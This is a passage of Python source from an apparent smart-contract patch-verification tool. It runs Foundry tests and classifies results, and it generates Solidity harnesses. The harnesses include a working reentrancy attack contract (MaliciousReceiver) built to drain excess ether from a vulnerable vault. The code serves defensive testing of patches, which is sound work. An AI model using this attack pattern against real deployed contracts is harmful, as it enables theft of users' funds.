                    test_results = _parse_forge_stdout(stdout)

                # ── Detect compilation failure ──────────────────────────
                if not test_results and proc.returncode != 0:
                    # No test results at all — likely compilation failure
                    is_compile_error = (
                        "compiler" in stderr.lower()
                        or "error" in stderr.lower()
                        or "solc" in stderr.lower()
                        or proc.returncode != 0
                    )
                    return {
                        "result_state": "INCONCLUSIVE",
                        "exploit_blocked": False,
                        "legitimate_flow_preserved": False,
                        "duration_ms": duration_ms,
                        "stdout": stdout,
                        "stderr": stderr,
                        "error_message": f"Patch compilation/execution failed: {stderr[:300] or stdout[:300]}",
                        "failure_kind": "compilation_error" if is_compile_error else "no_test_results",
                    }

                # ── Look up the two specific required tests by name ─────
                attack_test = _find_test_by_name(
                    test_results, "test_reentrancy_fails_on_patched()"
                )
                legit_test = _find_test_by_name(
                    test_results, "test_legitimate_withdrawal_on_patched()"
                )

                # ── Classify per-test results strictly ──────────────────
                # attack_blocked = True only if the attack test PASSED
                # (meaning the try/catch caught the revert or attacker balance check passed)
                if attack_test is None:
                    attack_blocked = False
                    attack_note = "Attack test not found in Forge output."
                elif attack_test.passed:
                    attack_blocked = True
                    attack_note = f"Attack test passed: {attack_test.reason or 'exploit blocked'}."
                else:
                    attack_blocked = False
                    attack_note = f"Attack test failed: {attack_test.reason or 'exploit may have succeeded'}."

                if legit_test is None:
                    legit_passed = False
                    legit_note = "Legitimate withdrawal test not found in Forge output."
                elif legit_test.passed:
                    legit_passed = True
                    legit_note = "Legitimate withdrawal works correctly."
                else:
                    legit_passed = False
                    legit_note = f"Legitimate withdrawal failed: {legit_test.reason or 'unknown reason'}."

                # ── Determine result_state ──────────────────────────────
                if attack_test is None or legit_test is None:
                    # Required tests missing — ambiguous, cannot classify
                    result_state = "INCONCLUSIVE"
                    failure_kind = "missing_required_tests"
                elif attack_blocked and legit_passed:
                    result_state = "NOT_REPRODUCED"  # Attack could not reproduce on patch
                    failure_kind = None
                elif attack_blocked and not legit_passed:
                    result_state = "REGRESSION"
                    failure_kind = "legitimate_functionality_broken"
                elif not attack_blocked:
                    result_state = "REPRODUCED"  # Attack succeeded even on patch
                    failure_kind = "exploit_not_blocked"
                else:
                    result_state = "INCONCLUSIVE"
                    failure_kind = "ambiguous_results"

                result = {
                    "result_state": result_state,
                    "exploit_blocked": attack_blocked,
                    "legitimate_flow_preserved": legit_passed,
                    "duration_ms": duration_ms,
                    "stdout": stdout,
                    "stderr": stderr,
                    "error_message": None if result_state not in ("INCONCLUSIVE",) else f"{attack_note} {legit_note}".strip(),
                }
                if failure_kind:
                    result["failure_kind"] = failure_kind
                return result

            except subprocess.TimeoutExpired:
                return {
                    "result_state": "INCONCLUSIVE",
                    "exploit_blocked": False,
                    "legitimate_flow_preserved": False,
                    "duration_ms": timeout_seconds * 1000,
                    "stdout": "",
                    "stderr": "TimeoutExpired",
                    "error_message": "Patch test execution timed out.",
                    "failure_kind": "timeout",
                }
            except Exception as e:
                return {
                    "result_state": "INCONCLUSIVE",
                    "exploit_blocked": False,
                    "legitimate_flow_preserved": False,
                    "duration_ms": int((time.time() - start_time) * 1000),
                    "stdout": "",
                    "stderr": str(e),
                    "error_message": str(e),
                    "failure_kind": "exception",
                }

    def _extract_gas_used(self, stdout: str) -> Optional[int]:
        match = re.search(r"\(gas:\s*(\d+)\)", stdout)
        if match:
            try:
                return int(match.group(1))
            except Exception:
                pass
        return None

    def _detect_contract_interfaces(self, contract_source: str, contract_name: str) -> Tuple[str, str, str]:
        """
        Infers deposit and withdrawal call signatures from the contract source code.
        Returns: (deposit_calldata, withdraw_calldata, reenter_calldata)
        """
        src = contract_source or ""

        # 1. Deposit Calldata
        if re.search(r'function\s+deposit\s*\(\s*uint256', src):
            deposit_call = 'abi.encodeWithSignature("deposit(uint256)", msg.value)'
            setup_deposit_call = 'abi.encodeWithSignature("deposit(uint256)", 10 ether)'
        elif re.search(r'function\s+depositFunds\s*\(\s*\)', src):
            deposit_call = 'abi.encodeWithSignature("depositFunds()")'
            setup_deposit_call = 'abi.encodeWithSignature("depositFunds()")'
        elif re.search(r'function\s+deposit\s*\(\s*\)', src):
            deposit_call = 'abi.encodeWithSignature("deposit()")'
            setup_deposit_call = 'abi.encodeWithSignature("deposit()")'
        elif re.search(r'receive\s*\(\s*\)\s*external\s*payable', src) and not re.search(r'function\s+deposit', src):
            deposit_call = '""'
            setup_deposit_call = '""'
        else:
            deposit_call = 'abi.encodeWithSignature("deposit()")'
            setup_deposit_call = 'abi.encodeWithSignature("deposit()")'

        # 2. Withdraw Calldata (and reentrant calldata)
        if re.search(r'function\s+withdraw\s*\(\s*uint256', src):
            withdraw_call = 'abi.encodeWithSignature("withdraw(uint256)", amountToWithdraw)'
            reenter_call = 'abi.encodeWithSignature("withdraw(uint256)", amountToWithdraw)'
        elif re.search(r'function\s+withdraw\s*\(\s*\)', src):
            withdraw_call = 'abi.encodeWithSignature("withdraw()")'
            reenter_call = 'abi.encodeWithSignature("withdraw()")'
        elif re.search(r'function\s+withdrawAll\s*\(\s*\)', src):
            withdraw_call = 'abi.encodeWithSignature("withdrawAll()")'
            reenter_call = 'abi.encodeWithSignature("withdrawAll()")'
        elif re.search(r'function\s+withdrawBalance\s*\(\s*\)', src):
            withdraw_call = 'abi.encodeWithSignature("withdrawBalance()")'
            reenter_call = 'abi.encodeWithSignature("withdrawBalance()")'
        elif re.search(r'function\s+withdrawFunds\s*\(\s*uint256', src):
            withdraw_call = 'abi.encodeWithSignature("withdrawFunds(uint256)", amountToWithdraw)'
            reenter_call = 'abi.encodeWithSignature("withdrawFunds(uint256)", amountToWithdraw)'
        elif re.search(r'function\s+withdrawFunds\s*\(\s*\)', src):
            withdraw_call = 'abi.encodeWithSignature("withdrawFunds()")'
            reenter_call = 'abi.encodeWithSignature("withdrawFunds()")'
        else:
            withdraw_call = 'abi.encodeWithSignature("withdraw(uint256)", amountToWithdraw)'
            reenter_call = 'abi.encodeWithSignature("withdraw(uint256)", amountToWithdraw)'

        return deposit_call, withdraw_call, reenter_call

    def _generate_reentrancy_harness(
        self,
        contract_name: str,
        compiler_version: str,
        contract_source: str = ""
    ) -> str:
        ver = compiler_version.replace("v", "").strip() or "0.8.20"
        deposit_calldata, withdraw_calldata, reenter_calldata = self._detect_contract_interfaces(
            contract_source, contract_name
        )

        return f"""// SPDX-License-Identifier: MIT
pragma solidity ^{ver};

import "../src/{contract_name}.sol";

interface Vm {{
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
}}

contract MaliciousReceiver {{
    address public target;
    uint256 public attackCount;
    uint256 public amountToWithdraw;
    uint256 public initialAttackerBalance;
    uint256 public finalAttackerBalance;
    uint256 public initialTargetBalance;
    uint256 public finalTargetBalance;
    bool public reentrancyAttempted;
    bool public reentrancySucceeded;

    constructor(address _target) {{
        target = _target;
    }}

    function executeAttack() external payable {{
        require(msg.value > 0, "Zero deposit");
        amountToWithdraw = msg.value;
        initialAttackerBalance = address(this).balance - msg.value;
        initialTargetBalance = address(target).balance;

        // 1. Initial deposit into target contract
        (bool dSuccess, ) = target.call{{value: msg.value}}({deposit_calldata});
        require(dSuccess, "Initial deposit failed");

        // 2. Initial withdrawal triggering receive() hook
        (bool wSuccess, ) = target.call({withdraw_calldata});
        require(wSuccess, "Initial withdrawal failed");

        finalAttackerBalance = address(this).balance;
        finalTargetBalance = address(target).balance;
    }}

    receive() external payable {{
        if (attackCount < 1 && address(target).balance >= amountToWithdraw) {{
            attackCount++;
            reentrancyAttempted = true;
            (bool rSuccess, ) = target.call({reenter_calldata});
            reentrancySucceeded = rSuccess;
        }}
    }}
}}

contract {contract_name}_ReplayTest {{
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    {contract_name} target;
    MaliciousReceiver attacker;

    function setUp() public {{
        target = new {contract_name}();
        attacker = new MaliciousReceiver(address(target));

        // Seed target contract with 10 ether of victim funds
        vm.deal(address(this), 50 ether);
        (bool success, ) = address(target).call{{value: 10 ether}}({deposit_calldata});
        if (!success) {{
            payable(address(target)).transfer(10 ether);
        }}
    }}

    function test_exploit_replay() public {{
        vm.deal(address(attacker), 1 ether);
        vm.prank(address(attacker));
        attacker.executeAttack{{value: 1 ether}}();

        // Must verify empirical reentrant execution succeeded and excess funds were extracted
        require(attacker.reentrancySucceeded(), "Reentrant call failed to execute (blocked or reverted)");
        require(attacker.finalAttackerBalance() > attacker.initialAttackerBalance() + 1 ether, "Attack failed to extract unauthorized funds");
        require(attacker.finalTargetBalance() < attacker.initialTargetBalance(), "Vault balance did not decrease");
    }}
}}
"""

    def _generate_patch_verification_harness(self, contract_name: str, compiler_version: str) -> str:
        ver = compiler_version.replace("v", "").strip() or "0.8.20"
        return f"""// SPDX-License-Identifier: MIT
pragma solidity ^{ver};

import "../src/{contract_name}.sol";

interface Vm {{
    function deal(address who, uint256 newBalance) external;
    function prank(address sender) external;
}}

contract PatchedAttacker {{
    address public target;
    uint256 public attackCount;

    constructor(address _target) {{
        target = _target;
    }}

    function executeAttack() external payable {{
        (bool s1, ) = target.call{{value: msg.value}}(abi.encodeWithSignature("deposit()"));
        require(s1, "Deposit failed");

        (bool s2, ) = target.call(abi.encodeWithSignature("withdraw(uint256)", msg.value));
        if (!s2) {{
            (s2, ) = target.call(abi.encodeWithSignature("withdraw()"));
        }}
    }}

    receive() external payable {{
        if (attackCount < 1 && address(target).balance >= msg.value) {{
            attackCount++;
            (bool s, ) = target.call(abi.encodeWithSignature("withdraw(uint256)", msg.value));
            if (!s) {{
                (s, ) = target.call(abi.encodeWithSignature("withdraw()"));
            }}
        }}
    }}
}}

contract PatchVerificationTest {{
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    {contract_name} target;
    PatchedAttacker attacker;

    function setUp() public {{
        target = new {contract_name}();
        attacker = new PatchedAttacker(address(target));

        vm.deal(address(this), 20 ether);
        (bool s, ) = address(target).call{{value: 10 ether}}(abi.encodeWithSignature("deposit()"));
        if (!s) {{
            payable(address(target)).transfer(10 ether);
        }}
    }}

    function test_reentrancy_fails_on_patched() public {{
        vm.deal(address(attacker), 1 ether);
        vm.prank(address(attacker));
        try attacker.executeAttack{{value: 1 ether}}() {{
            require(address(attacker).balance <= 1 ether, "Attack drained funds from patched contract");
        }} catch {{
        }}
    }}

    function test_legitimate_withdrawal_on_patched() public {{
        address user = address(0xCAFE);
        vm.deal(user, 2 ether);

        vm.prank(user);
        (bool s1, ) = address(target).call{{value: 2 ether}}(abi.encodeWithSignature("deposit()"));
        require(s1, "User deposit failed");

        vm.prank(user);
        (bool s2, ) = address(target).call(abi.encodeWithSignature("withdraw(uint256)", 2 ether));
        if (!s2) {{
            (s2, ) = address(target).call(abi.encodeWithSignature("withdraw()"));
        }}
        require(s2, "User withdraw failed on patched contract");
    }}
}}
"""

foundry_runner = FoundryRunner()
